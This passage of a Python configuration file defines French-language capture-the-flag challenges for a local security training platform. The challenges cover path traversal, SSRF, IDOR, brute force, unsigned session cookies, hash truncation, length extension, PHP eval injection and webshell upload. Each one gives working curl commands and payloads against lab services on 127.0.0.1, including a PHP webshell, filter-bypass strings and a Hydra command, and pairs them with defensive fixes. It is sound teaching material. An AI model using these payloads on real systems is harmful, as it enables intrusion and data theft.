`os.path.join(base, chemin)` **ignore complètement `base`** si `chemin` est un chemin
**absolu** (commence par `/`) :
```python
>>> os.path.join("/app/bibliotheque", "almanach.txt")
'/app/bibliotheque/almanach.txt'
>>> os.path.join("/app/bibliotheque", "/flag.txt")
'/flag.txt'          # base totalement abandonnée !
```
Ce comportement est documenté et volontaire côté Python — et totalement ignoré par la plupart
des développeurs qui pensent que `os.path.join` "sécurise" un chemin. Ce n'est pas sa fonction :
il ne fait que construire un chemin, jamais le valider.

**1. Fonctionnement normal :**
```bash
curl -s "http://127.0.0.1:5016/?livre=almanach.txt"
```

**2. Et maintenant ?** Un fichier `flag.txt` existe à la racine de ce "disque" simulé. Relis
l'exemple Python ci-dessus : quelle forme de `chemin`, donnée au paramètre `livre`, fait
disparaître `base` entièrement et atteint directement la racine ?

Ce piège apparaît énormément en vrai (gestion de fichiers uploadés, téléchargement de rapports) :
`os.path.join` avec un deuxième argument non contrôlé n'empêche JAMAIS de sortir du dossier
prévu — ni avec `../`, ni avec un chemin absolu.""",
        "hint": "Aucun `../` n'est nécessaire ici. Quelle forme de chemin, dans l'exemple Python ci-dessus, fait complètement disparaître `base` ? Donne cette forme-là comme nom de livre.",
        "defense": """### Comment le sceau se brise
```bash
curl -s "http://127.0.0.1:5016/?livre=/flag.txt"
```
Un chemin absolu (`/flag.txt`) fait ignorer `base` par `os.path.join` — aucun `../` requis.

### La correction
Après construction du chemin, le **résoudre** (`os.path.realpath`) et vérifier qu'il
reste sous le dossier autorisé — seule vérification fiable. Encore mieux : refuser d'emblée toute
entrée contenant `/` ou commençant par `/`, un nom de fichier légitime n'en a jamais besoin.""",
    },
    {
        "key": "p_lfi_hard",
        "name": "L'Archiviste Méfiant — LFI Filtre Contournable (Difficile)",
        "category": "5 — L'Archive des Humains (Fichiers)",
        "value": 275,
        "difficulty": "Difficile",
        "base_url": "http://127.0.0.1:5017",
        "description": """Liste blanche d'extension (`.txt` uniquement) + filtre anti-traversal en une seule
passe.

> Adaptation CHRONOS : système de fichiers simulé en mémoire (voir les deux autres quêtes LFI).

**Deux protections, deux angles morts.** (1) La liste blanche d'extension ne dit RIEN sur les
dossiers traversés pour y arriver — si la cible se termine déjà par `.txt`, elle ne bloque rien.
(2) Le filtre fait `nom.replace("../", "")` **en UNE SEULE passe**, pas en boucle.

**1. Vérifier que le filtre marche :**
```bash
curl -s "http://127.0.0.1:5017/?doc=../../flag.txt"      # bloqué
curl -s "http://127.0.0.1:5017/?doc=../../flag"           # rejeté (pas .txt)
```

**2. Comprendre précisément le filtre.** `name.replace("../", "")` ne s'exécute qu'**une seule
fois** sur toute la chaîne, pas en boucle. Si ta chaîne d'entrée contient un motif qui, une fois
le premier `"../"` retiré de chaque occurrence, laisse RÉAPPARAÎTRE un `"../"` complet par
chevauchement — ce retrait "en une passe" peut reconstruire exactement ce qu'il croyait avoir
supprimé. Expérimente en Python pur, hors ligne, avec différentes façons de doubler points et
barres obliques devant une séquence `../../` cible, et observe ce que `.replace("../", "")`
en fait.

**3. Exploiter.** Construis une entrée qui (a) se termine par `.txt` (passe la liste blanche
d'extension) et (b) redevient la séquence de traversal voulue une fois le filtre appliqué une
seule fois.""",
        "hint": "`\"....//....//flag.txt\".replace(\"../\", \"\")` — essaie cette ligne en Python et regarde ce qu'elle donne. Le filtre ne s'exécute qu'une fois : que se passe-t-il si le retrait d'un motif en fait réapparaître un autre ?",
        "defense": """### Comment le sceau se brise
```bash
curl -s "http://127.0.0.1:5017/?doc=....//....//flag.txt"
```
Se termine par `.txt` (passe la liste blanche), et `"....//....//flag.txt".replace("../", "")`
redevient `../../flag.txt` après le retrait des deux occurrences de `../` en une seule passe
(chaque `....//` contient littéralement `../` en son centre une fois qu'on retire le `../` du
début) — remonte jusqu'au flag.

### La correction
Ne jamais nettoyer en **retirant** un motif : valider le CHEMIN RÉEL final (realpath +
vérification de préfixe), qui ne se laisse pas tromper par un dédoublement de motifs. Si un
filtre par retrait est quand même utilisé, le faire tourner en boucle jusqu'à stabilité.""",
    },
    {
        "key": "p_ssrf",
        "name": "Le Familier Naïf — SSRF (Pivot Réseau Interne)",
        "category": "7 — Les Voies du Sorcier (SSRF)",
        "value": 200,
        "difficulty": "Normal",
        "base_url": "http://127.0.0.1:5005",
        "description": """Un service d'« aperçu de lien » du sorcier : récupère côté serveur n'importe quelle URL
fournie, sans restriction de schéma ni d'hôte. Un service d'administration interne existe, non
lié dans l'interface.

> Adaptation CHRONOS : sans Docker, il n'existe plus de vrai réseau interne isolé — le service
> "interne" tourne sur cette même machine, à un port non annoncé. Rien ne t'empêcherait
> techniquement de le requêter toi-même en direct ; fais-le quand même **via** cette quête
> (c'est le geste SSRF qu'on pratique). En vrai déploiement, une vraie segmentation réseau (ou
> un conteneur Docker) rendrait l'accès direct impossible.

*(Théorie du SSRF : voir la page* **Les Cours** *, section 7.)*

**1. Confirmer :**
```bash
curl -s "http://127.0.0.1:5005/?url=http://example.com"
```

**2. Pivoter vers le service interne** (nom conservé du dépôt d'origine, résolu automatiquement) :
```bash
curl -s "http://127.0.0.1:5005/?url=http://ssrf-internal:5000/internal/flag"
```""",
        "hint": "Le service interne s'appelle `ssrf-internal`, sur le port `5000` — passe cette URL comme valeur du paramètre `url`, exactement comme tu as passé `http://example.com` pour confirmer la faille.",
        "defense": """**Liste blanche** stricte de domaines/IP autorisés pour les requêtes sortantes
serveur — jamais de liste noire. Bloquer les plages privées/loopback **au niveau réseau**, pas
seulement en filtrant la chaîne. Désactiver les redirections HTTP automatiques (`allow_redirects=False`).""",
    },
    {
        "key": "p_ssrf_easy",
        "name": "L'Apprenti Sorcier Distrait — SSRF (Facile, Panneau Local)",
        "category": "7 — Les Voies du Sorcier (SSRF)",
        "value": 75,
        "difficulty": "Facile",
        "base_url": "http://127.0.0.1:5018",
        "description": """Un aperçu d'URL sans restriction, proposé par un apprenti sorcier. Un panneau d'admin
tourne sur `127.0.0.1`, pensant être protégé puisqu'il n'écoute que la boucle locale.

`127.0.0.1` ne signifie pas "privé" ou "sécurisé" — ça signifie "cette même machine, quel que
soit le code qui pose la question". La fonctionnalité d'aperçu d'URL tourne, elle aussi, sur
cette même machine : un SSRF vers `127.0.0.1` l'atteint directement.

**1. Repérer l'indice :**
```bash
curl -s http://127.0.0.1:5018/robots.txt
```
Une entrée `Disallow` pointe vers un panneau d'administration que quelqu'un préférerait discret.

**2. Exploiter :**
```bash
curl -s "http://127.0.0.1:5018/?url=http://127.0.0.1:5091/admin"
```
Le serveur va chercher cette URL **depuis lui-même** — le panneau, jamais lié publiquement,
répond quand même et renvoie le flag.""",
        "hint": "Regarde `robots.txt` : il révèle le port exact du panneau d'admin local à viser avec `?url=`.",
        "defense": """Jamais de confiance dans une adresse réseau pour faire office de contrôle d'accès :
un service interne doit être protégé par une **authentification réelle**, pas la convention
`127.0.0.1`. Liste blanche de domaines/IP (jamais liste noire) pour toute URL fournie par l'utilisateur.""",
    },
    {
        "key": "p_ssrf_hard",
        "name": "Le Sorcier Soupçonneux — SSRF Liste Noire Contournable (Difficile)",
        "category": "7 — Les Voies du Sorcier (SSRF)",
        "value": 300,
        "difficulty": "Difficile",
        "base_url": "http://127.0.0.1:5019",
        "description": """Une vraie liste noire bloque les hôtes internes évidents (`internal`, `127.0.0.1`,
`localhost`, `169.254`, `0.0.0.0`, le nom exact du service interne).

Le problème n'est pas l'absence de protection, mais sa nature : une **liste noire** de noms
d'hôte ne peut bloquer que ce qu'elle connaît. Le service cible a été renommé un jour,
mais son ancien nom DNS a été conservé "pour ne rien casser" — la liste noire, mise à jour pour
le nouveau nom, ignore totalement l'ancien.

**1. Confirmer que le filtre marche :**
```bash
curl -s "http://127.0.0.1:5019/?url=http://ssrf-hard-internal:5000/internal/flag"
# -> "Hôte bloqué par la politique de sécurité réseau."
```

**2. Trouver l'alias non filtré.** Le même service interne répond sous (au moins) deux noms :
celui, actuel, que la liste noire bloque — et un ancien nom DNS hérité, jamais retiré du
réseau, que la liste noire ne connaît pas car elle n'a été mise à jour que pour le nouveau nom.
Un service "legacy" gardant un nom d'API hérité pour la compatibilité est un scénario
d'entreprise classique : quel genre de nom une ancienne passerelle d'API aurait-elle pu garder ?

**Autres contournements de liste noire d'hôte** (connaissances générales, pas forcément utiles
ici) : encodage décimal/octal/hex de l'IP, IPv6 `[::1]`, DNS rebinding, redirection HTTP 302
suivie automatiquement.""",
        "hint": "Le même service interne répond sous deux noms DNS : le nouveau (bloqué) et un alias hérité que la liste noire ne connaît pas. Le nom de l'alias évoque une ancienne passerelle d'API, gardée « pour ne rien casser ».",
        "defense": """### Comment le sceau se brise
```bash
curl -s "http://127.0.0.1:5019/?url=http://legacy-api-gateway:5000/internal/flag"
```
`legacy-api-gateway` ne contient aucun motif de la liste noire — atteint EXACTEMENT le même
service que `ssrf-hard-internal`, et renvoie le flag.

### La correction
**Ne jamais filtrer un SSRF par liste noire de noms d'hôte.** Résoudre le nom en
adresse IP et vérifier CETTE adresse contre les plages privées — un alias DNS ne change pas l'IP
réelle. Segmentation réseau réelle en défense en profondeur, jamais un seul filtre applicatif.""",
    },
    {
        "key": "p_idor",
        "name": "Le Péage Mal Gardé — IDOR",
        "category": "3 — Les Ponts du Troll (Contrôle d'accès)",
        "value": 100,
        "difficulty": "Normal",
        "base_url": "http://127.0.0.1:5006",
        "description": """Réseau Pro, mini réseau social, repris par le péage du pont du troll. Connecte-toi avec
`alice / alicepass123`, puis regarde l'appel `/api/user/<id>/profile`.

*(Théorie de l'IDOR, BOLA inclus : voir la page* **Les Cours** *, section 3.)*

**1. Se connecter et observer :**
```bash
curl -s -c cookies.txt http://127.0.0.1:5006/ -d "username=alice" -d "password=alicepass123"
curl -s -b cookies.txt http://127.0.0.1:5006/api/user/2/profile
```

**2. Changer l'id.** Rien, côté serveur, ne vérifie que l'id demandé t'appartient — essaie
d'autres valeurs avec la même requête, y compris des valeurs qui ne ressembleraient pas à un
compte créé normalement. Le compte admin existe forcément : quel genre d'id aurait-il ?

**Codes HTTP, signal à repérer :** `401` (pas connecté) et `404` (id inexistant) sont corrects,
mais un `200` sur un id qui n'est pas le tien **aurait dû être un 403** ("je sais qui tu es, et
ce n'est pas le tien").""",
        "hint": "Connecte-toi en alice (son propre id est 2), puis change juste le nombre dans `/api/user/<id>/profile` — rien ne vérifie que l'id demandé t'appartient. Un compte admin mémorable n'a pas forcément un petit numéro séquentiel.",
        "defense": """### Comment le sceau se brise
```bash
curl -s -b cookies.txt http://127.0.0.1:5006/api/user/1337/profile
```
Le profil admin (id=1337) sort, flag inclus — sans aucune vérification de propriété.

### La correction
Chaque accès à un objet doit vérifier : **cet utilisateur a-t-il le droit sur CET id
précis ?**, pas juste "est-il connecté". Centraliser cette vérification (décorateur/middleware) —
c'est l'oubli d'UNE SEULE route qui crée la faille.""",
    },
    {
        "key": "p_idor_easy",
        "name": "Les Jetons de Passage — IDOR (Facile)",
        "category": "3 — Les Ponts du Troll (Contrôle d'accès)",
        "value": 75,
        "difficulty": "Facile",
        "base_url": "http://127.0.0.1:5012",
        "description": """Le site du péage du petit pont de bois, sans aucune authentification. Chaque passage
génère un jeton à `/recu/<id>`.

*(Théorie de l'IDOR : voir la page* **Les Cours** *, section 3.)*

**1. Observer le fonctionnement normal :**
```bash
curl -s http://127.0.0.1:5012/ -d "client=Test&items=1x Pomme" | grep -o '/recu/[0-9]*'
```

**2. Changer l'id pour lire le reçu #1** — un reçu de test oublié par l'équipe qui a mis le site
en ligne :
```bash
curl -s http://127.0.0.1:5012/recu/1
```

**3. `robots.txt` confirme** (`Disallow: /recu/1`) — un signal classique qu'un chemin précis
contient quelque chose de sensible.

Le réflexe à avoir en reconnaissance : **si tu vois un numéro dans une URL, essaie de le
changer.**""",
        "hint": "Visite directement `/recu/1` — c'est le tout premier reçu jamais créé, sans aucune authentification requise.",
        "defense": """Toute ressource non publique par nature doit être protégée par une **authentification
ET une autorisation** (vérifier que le demandeur a le droit sur CET objet), jamais par la seule
discrétion de son identifiant. Un UUID réduit l'énumération mais ne remplace jamais ce contrôle.""",
    },
    {
        "key": "p_idor_hard",
        "name": "Le Registre du Péager — IDOR (Difficile, UUID + JWT)",
        "category": "3 — Les Ponts du Troll (Contrôle d'accès)",
        "value": 250,
        "difficulty": "Difficile",
        "base_url": "http://127.0.0.1:5013",
        "description": """API JSON. Comptes : `Alice la Marchande / alicepass123`, `Bob le Forgeron / bobpass123`.

*(Théorie de l'IDOR et du BOLA : voir la page* **Les Cours** *, section 3 — un id UUID non
devinable ne remplace jamais le contrôle d'autorisation.)* Scénario complet ici : (1) une fuite
d'identifiant ailleurs dans l'app, (2) une route de lecture qui vérifie l'authentification mais
pas la propriété — alors que **la route d'écriture, elle, la vérifie correctement** (le vrai
piège pédagogique : sécuriser l'action "dangereuse" et oublier que la lecture seule expose
déjà tout).

**1. Se connecter :**
```bash
curl -s http://127.0.0.1:5013/api/login -H "Content-Type: application/json" \\
  -d '{"nom":"Alice la Marchande","password":"alicepass123"}'
```

**2. Fuiter l'UUID du Chancelier via l'annuaire public** (sans connexion) :
```bash
curl -s "http://127.0.0.1:5013/api/annuaire?nom=chancelier"
```
Renvoie plus que nécessaire : nom, rôle, **et l'uuid interne**.

**3. Exploiter l'IDOR en lecture** avec TON token et l'UUID du Chancelier :
```bash
curl -s "http://127.0.0.1:5013/api/registre/<uuid_du_chancelier>" -H "Authorization: Bearer $TOKEN"
```

**4. Vérifier que l'écriture, elle, est protégée** (PATCH sur le même uuid → `403`) : même
application, deux routes, deux niveaux de protection différents.""",
        "hint": "L'annuaire public (`/api/annuaire?nom=...`) fuite l'uuid du Chancelier — utilise-le ensuite sur `GET /api/registre/<uuid>` avec ton propre token.",
        "defense": """Chaque route qui accède à un objet doit répéter la vérification de propriété — **y
compris les routes de lecture seule**. Centraliser cette vérification pour qu'une nouvelle route
en hérite automatiquement. Ne jamais renvoyer un identifiant interne dans une réponse publique
sans avoir vérifié qu'aucune donnée sensible n'y est reliée.""",
    },
    {
        "key": "p_bruteforce",
        "name": "La Porte sans Verrou — Brute Force d'Authentification",
        "category": "2 — Les Forges Naines (Authentification)",
        "value": 100,
        "difficulty": "Normal",
        "base_url": "http://127.0.0.1:5007",
        "description": """Le registre d'entrée de la forge, aucune limite de tentatives sur le formulaire de
connexion. Wordlist fournie : `quests/bruteforce/wordlist.txt` (154 mots de passe courants).

*(Théorie du brute force d'authentification : voir la page* **Les Cours** *, section 2.)* Ici,
le message d'erreur diffère en plus selon que le compte existe ("Utilisateur inconnu" vs "Mot de
passe incorrect") — ça permet d'énumérer les comptes valides avant même de bruteforcer.

**1. Repérer la faille d'énumération :**
```bash
curl -s http://127.0.0.1:5007/ -d "username=admin" -d "password=x" | grep -o "Mot de passe incorrect\\|Utilisateur inconnu"
```

**2. Brute force avec Hydra :**
```bash
hydra -l admin -P quests/bruteforce/wordlist.txt localhost -s 5007 http-post-form \\
  "/:username=^USER^&password=^PASS^:Mot de passe incorrect"
```

**3. Script Python simple :**
```python
import requests
URL = "http://127.0.0.1:5007/"
for pwd in open("quests/bruteforce/wordlist.txt").read().split():
    r = requests.post(URL, data={"username": "admin", "password": pwd})
    if "Mot de passe incorrect" not in r.text:
        print("Trouvé:", pwd); break
```""",
        "hint": "Essaie chaque mot de `wordlist.txt` comme mot de passe du compte `admin` — aucune limite de tentatives ne t'arrêtera.",
        "defense": """Limiter le nombre de tentatives (rate limiting) par IP ET par compte. Message d'erreur
**identique** que le compte existe ou non. MFA. Hash de mot de passe lent et salé (bcrypt/argon2)
pour limiter les dégâts d'un brute force hors-ligne en cas de fuite de la base.""",
    },
    {
        "key": "p_session",
        "name": "Le Sceau Falsifiable — Attaque de Session",
        "category": "2 — Les Forges Naines (Authentification)",
        "value": 150,
        "difficulty": "Normal",
        "base_url": "http://127.0.0.1:5008",
        "description": """Connecte-toi avec `alice / alicepass123`, puis examine le cookie `token`.

*(Théorie des jetons de session non signés : voir la page* **Les Cours** *, section 2.)* Après
connexion, le serveur pose un cookie `token` qui est juste du JSON encodé en Base64
(`{"user":"alice","role":"user"}`), **sans aucune signature**.

**1. Lire son propre cookie :**
```bash
curl -s -c cookies.txt http://127.0.0.1:5008/ -d "username=alice" -d "password=alicepass123"
python3 -c "import base64,sys;print(base64.urlsafe_b64decode(sys.argv[1]))" "<valeur_du_cookie>"
```

**2. Et maintenant ?** Le JSON décodé contient un champ qui décide de tes droits. Base64 est
réversible dans les deux sens, sans aucune clé : rien n'empêche de modifier ce champ, ré-encoder,
et renvoyer le tout sur `/admin` à la place du cookie original.""",
        "hint": "Le cookie `token` est juste du Base64(JSON) — décode-le, repère le champ qui dit qui tu es, change sa valeur pour celle qu'aurait un compte administrateur, réencode en Base64, et renvoie ce nouveau cookie sur `/admin`.",
        "defense": """### Comment le sceau se brise
```bash
python3 -c "
import base64, json
print(base64.urlsafe_b64encode(json.dumps({'user':'alice','role':'admin'}).encode()).decode())
"
curl -s -b "token=<NOUVEAU_TOKEN>" http://127.0.0.1:5008/admin
```
`role` passe de `"user"` à `"admin"` dans le JSON décodé, puis on réencode et on renvoie —
aucune signature ne détecte la modification.

### La correction
Toute donnée d'autorisation côté client doit être **signée** (sessions Flask
standard, JWT signé) — signer n'est pas chiffrer, mais rend la modification détectable. Mieux :
session opaque, où seul un identifiant aléatoire part côté client, le rôle restant en base. Cookies
`HttpOnly` + `Secure` + `SameSite`.""",
    },
    {
        "key": "cr_hashtrunc",
        "name": "Le Sceau Tronqué — Hash Tronqué (16 bits)",
        "category": "6 — Le Trésor du Dragon (Cryptographie)",
        "value": 100,
        "difficulty": "Normal",
        "base_url": "http://127.0.0.1:5020",
        "description": """Un garde publie, comme "preuve de possession" low-cost d'un jeton secret, les 4
premiers caractères hexadécimaux (16 bits) de son SHA-256 — jamais le hash complet, jamais le
jeton. `GET /` affiche ce préfixe publié.

*(Théorie des hashs tronqués : voir la page* **Les Cours** *, section 6.)*

**Le piège à éviter : tu n'as PAS besoin du jeton d'origine.** `POST /verify` avec
`{"candidate": "..."}` renvoie le flag si le SHA-256 de ta chaîne candidate commence par le même
préfixe de 4 caractères que celui publié — n'importe quelle chaîne qui collide sur ces 16 bits
suffit, qu'elle ait le moindre rapport avec le jeton réel ou non.

**Méthode.** Écris un script qui génère des chaînes (aléatoires ou incrémentales), calcule leur
SHA-256 **localement** (`hashlib.sha256` en Python, `crypto.subtle.digest` en JS), et n'envoie à
`/verify` que celle qui correspond déjà au préfixe publié — ne fais surtout pas des dizaines de
milliers de requêtes HTTP une par une.
""",
        "hint": "Avec 4 caractères hexadécimaux publiés, il n'y a que 16^4 = 65536 préfixes possibles. Combien de chaînes au hasard faut-il essayer, en moyenne, avant d'en trouver une qui tombe sur CE préfixe précis ? Calcule-le localement, pas requête par requête.",
        "defense": """Ne jamais tronquer un hash cryptographique pour l'utiliser comme preuve de
possession ou de connaissance d'un secret : la sécurité d'un hash de n bits dépend de ses n bits
complets, pas d'une fraction. Si une preuve plus courte est nécessaire pour l'affichage, utiliser
un protocole prévu pour cela (preuve à divulgation nulle de connaissance), jamais une simple
troncature.""",
    },
    {
        "key": "cr_hashext",
        "name": "Le Parchemin Allongé — Extension de Longueur (SHA-256)",
        "category": "6 — Le Trésor du Dragon (Cryptographie)",
        "value": 150,
        "difficulty": "Difficile",
        "base_url": "http://127.0.0.1:5021",
        "description": """Un contrôle d'accès "fait maison" calcule `mac = SHA256(secret || message)`, sans
HMAC. `GET /` renvoie un couple légitime `(message, mac)` ainsi que la **longueur en octets** du
secret — jamais le secret lui-même.

*(Théorie de l'extension de longueur et de Merkle-Damgård : voir la page* **Les Cours** *, section 6.)*

**Méthode.** Un outil dédié calcule pour toi le bourrage MD exact et le nouveau mac, à partir de :
l'algorithme (`sha256`), le message original, le mac original, la longueur du secret, et la
donnée à ajouter — cherche `hlextend` (Python, `pip install hlextend`) ou `hashpump` (CLI). Le
contrôle serveur cherche juste la sous-chaîne `role=admin` n'importe où dans le message étendu :
le format exact du séparateur n'a pas besoin d'être deviné précisément.
`POST /verify` avec `{"message_hex": "...", "mac": "..."}` renvoie le flag sur forgerie valide.
""",
        "hint": "L'outil de length-extension a besoin de 4 informations : l'algorithme, le (message, mac) légitime donné par l'oracle, et la longueur du secret — jamais sa valeur. Donne-lui aussi la donnée à ajouter, et il calcule le bourrage ET le nouveau mac pour toi.",
        "defense": """Ne jamais construire un MAC comme `H(secret || message)` avec un hash de type
Merkle-Damgård (MD5, SHA-1, SHA-256, SHA-512) : c'est systématiquement vulnérable à l'extension de
longueur. Toujours utiliser **HMAC** (`HMAC-SHA256`, etc.), dont la double application du hash
neutralise précisément cette attaque — ou un hash "sponge" (SHA-3/BLAKE2/BLAKE3), non sujet à ce
problème même en mode `H(secret||message)`.""",
    },
    {
        "key": "p_php_eval",
        "name": "Le Parchemin Exécutable — Injection de Code PHP (eval)",
        "category": "4 — Le Camp des Orcs (Injection)",
        "value": 175,
        "difficulty": "Normal",
        "base_url": "http://127.0.0.1:5022",
        "description": """Une « calculatrice de runes » en PHP évalue ton expression avec
`eval("return " . $_GET['expr'] . ";")`. Or **tout ce qui entre dans `eval()` est du code PHP** —
pas seulement de l'arithmétique. Une fonction système PHP (`system`, `shell_exec`, `passthru`,
backticks) exécute alors une commande.

> Adaptation CHRONOS : le PHP est **simulé** (aucun interpréteur PHP, aucun `subprocess`, aucun
> `eval`/`exec` Python sur ton entrée) — rien ne s'exécute sur ta machine. Seul le comportement
> observable est fidèle.

*(Théorie de l'injection de code : voir la page* **Les Cours** *, section 4.)*

**1. Confirmer que c'est bien `eval` et pas une simple calculatrice :**
```
?expr=7*6        → 42
?expr=phpinfo()  → la version PHP s'affiche
```

**2. Exécuter une commande** (plusieurs écritures équivalentes) :
```bash
curl -s "http://127.0.0.1:5022/?expr=system('cat /flag.txt')"
curl -s "http://127.0.0.1:5022/?expr=shell_exec('cat flag.txt')"
curl -s "http://127.0.0.1:5022/?expr=`cat /flag.txt`"
```
`ls` liste les fichiers, `cat flag.txt` révèle le sceau.""",
        "hint": "La page évalue du code PHP, pas de l'arithmétique. Mets-y un appel système : `?expr=system('cat /flag.txt')`.",
        "defense": """### Comment le sceau se brise
```bash
curl -s "http://127.0.0.1:5022/?expr=system('cat /flag.txt')"
```

### La correction
Ne JAMAIS passer d'entrée utilisateur à `eval()`. Pour évaluer une expression arithmétique, un
parseur dédié (liste blanche de tokens `0-9 + - * / ( )`) suffit — jamais `eval`. En PHP, aucune
fonction `eval`/`assert`/`create_function` ne doit toucher une valeur contrôlée par l'utilisateur,
et `disable_functions` doit couper `system`, `shell_exec`, `passthru`, `exec`, `popen`, `proc_open`.""",
    },
    {
        "key": "p_php_upload",
        "name": "Le Grimoire Téléversé — Upload de Webshell PHP",
        "category": "5 — L'Archive des Humains (Fichiers)",
        "value": 150,
        "difficulty": "Facile",
        "base_url": "http://127.0.0.1:5023",
        "description": """Le dépôt de parchemins accepte **n'importe quel fichier** et le sert ensuite
depuis `/uploads/<nom>`. Pire : il **exécute** les fichiers `.php`. Téléverse un *webshell* — une
petite page PHP qui exécute la commande que tu lui passes — puis appelle-le.

> Adaptation CHRONOS : PHP **simulé**, fichiers téléversés gardés **en mémoire** (jamais écrits
> sur ton disque), aucune exécution réelle.

*(Théorie : upload non restreint → RCE. Voir* **Les Cours** *, section 5.)*

**1. Écrire le webshell** `shell.php` :
```php
<?php system($_GET['c']); ?>
```

**2. Le téléverser puis l'appeler** :
```bash
curl -s -F "f=@shell.php" http://127.0.0.1:5023/
curl -s "http://127.0.0.1:5023/uploads/shell.php?c=cat%20/flag.txt"
```
Sans outil : utilise le formulaire de la page, puis ouvre
`http://127.0.0.1:5023/uploads/shell.php?c=cat /flag.txt`.""",
        "hint": "Un fichier `.php` déposé est exécuté par le serveur. Téléverse `<?php system($_GET['c']); ?>` dans `shell.php`, puis ouvre `/uploads/shell.php?c=cat /flag.txt`.",
        "defense": """### Comment le sceau se brise
```bash
printf '<?php system($_GET["c"]); ?>' > shell.php
curl -s -F "f=@shell.php" http://127.0.0.1:5023/
curl -s "http://127.0.0.1:5023/uploads/shell.php?c=cat /flag.txt"
```

### La correction
Valider le type par le contenu (pas l'extension), stocker les fichiers HORS de la racine web,
les servir avec un `Content-Type` fixe et **jamais** interprétés (pas de handler PHP sur le
dossier d'upload), renommer avec un identifiant aléatoire et une extension en liste blanche
(`.png`, `.pdf`...). Un `.php` téléversé ne doit jamais pouvoir être exécuté.""",
    },
    {
        "key": "p_php_filter",
        "name": "Le Sceau du Scribe — Upload Filtré (Balise PHP Héritée)",
        "category": "5 — L'Archive des Humains (Fichiers)",
        "value": 300,
        "difficulty": "Difficile",
        "base_url": "http://127.0.0.1:5024",
        "description": """Même dépôt que « Le Grimoire Téléversé », mais **durci** : un filtre refuse
tout fichier contenant la séquence `<?` (donc `<?php` **et** `<?=`). Le webshell classique est
bloqué. Pourtant le moteur PHP connaît une **autre** ouverture de code, sans `<?`.

> Adaptation CHRONOS : PHP **simulé**. Le moteur reconnaît les deux syntaxes d'ouverture ; le
> filtre, lui, n'en connaît qu'une.

*(Voir* **Les Cours** *, section 5 — sous-type « contournement de filtre d'upload ».)*

**1. La balise héritée.** PHP 5 acceptait `<script language="php"> ... </script>` comme bloc de
code. Elle a été **supprimée en PHP 7.0** (RFC *Remove alternative PHP tags*) — mais ce filtre
n'a jamais été mis à jour, et il ne cherche que `<?`.

**2. Le parchemin de contournement** `bypass.php` :
```php
<script language="php">system('cat /flag.txt');</script>
```

**3. Téléverser puis appeler** :
```bash
curl -s -F "f=@bypass.php" http://127.0.0.1:5024/
curl -s "http://127.0.0.1:5024/uploads/bypass.php"
```
(Pas de `<?` dans le fichier → le filtre laisse passer ; le moteur exécute quand même.)""",
        "hint": "Le filtre ne bloque que `<?`. La balise héritée `<script language=\"php\">system('cat /flag.txt');</script>` ouvre du code PHP sans `<?` — téléverse-la dans un `.php`.",
        "defense": """### Comment le sceau se brise
```bash
printf '<script language="php">system("cat /flag.txt");</script>' > bypass.php
curl -s -F "f=@bypass.php" http://127.0.0.1:5024/
curl -s "http://127.0.0.1:5024/uploads/bypass.php"
```

### La correction
Une liste noire de motifs est toujours contournable (balises héritées, casse, encodage, doubles
extensions `.php.jpg`, `.phtml`/`.php5`...). La vraie défense est une **liste blanche** : stocker
hors racine web, servir avec un `Content-Type` fixe non exécuté, renommer avec une extension
autorisée. Ne jamais faire reposer la sécurité d'un upload sur la détection d'une chaîne interdite.""",
    },
]


# Trié par catégorie (tri stable : l'ordre relatif à l'intérieur d'une même
# catégorie est conservé) pour que CTFd affiche les salles dans l'ordre de la
# carte d'Elyndor (0, I, II, ... VII), peu importe l'ordre d'écriture ici.
CHALLENGES = sorted(
    ONBOARDING_CHALLENGES + WEB_CHALLENGES + CRYPTO_CHALLENGES + WEB2_CHALLENGES,
    key=lambda c: c["category"],
)

# Rétro-compatibilité : certains scripts (tests) itèrent juste sur les quêtes "Web"
# attaquables sur l'intranet VulnCorp.
WEB_KEYS = {c["key"] for c in WEB_CHALLENGES}

# Quêtes portées du Grimoire de Polygone, avec leur propre serveur Flask (voir
# quests/<key>/app.py et run.py). Chacune a un flag et une difficulté propres.
WEB2_KEYS = {c["key"] for c in WEB2_CHALLENGES}
